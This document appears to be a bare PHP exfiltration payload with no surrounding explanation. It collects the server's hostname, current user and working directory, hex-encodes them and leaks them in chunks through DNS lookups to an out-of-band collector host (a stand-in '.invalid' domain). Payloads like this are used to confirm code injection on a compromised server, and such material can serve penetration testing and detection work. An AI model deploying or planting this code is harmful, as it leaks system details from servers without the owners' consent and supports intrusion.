<?php
$i = php_uname('n') . ';' . get_current_user() . ';' . getcwd();
$p = str_split(bin2hex($i), 60);
foreach ($p as $n => $chunk) {
    dns_get_record($n . '.' . $chunk . '.t.oast-host.invalid', DNS_A);
}
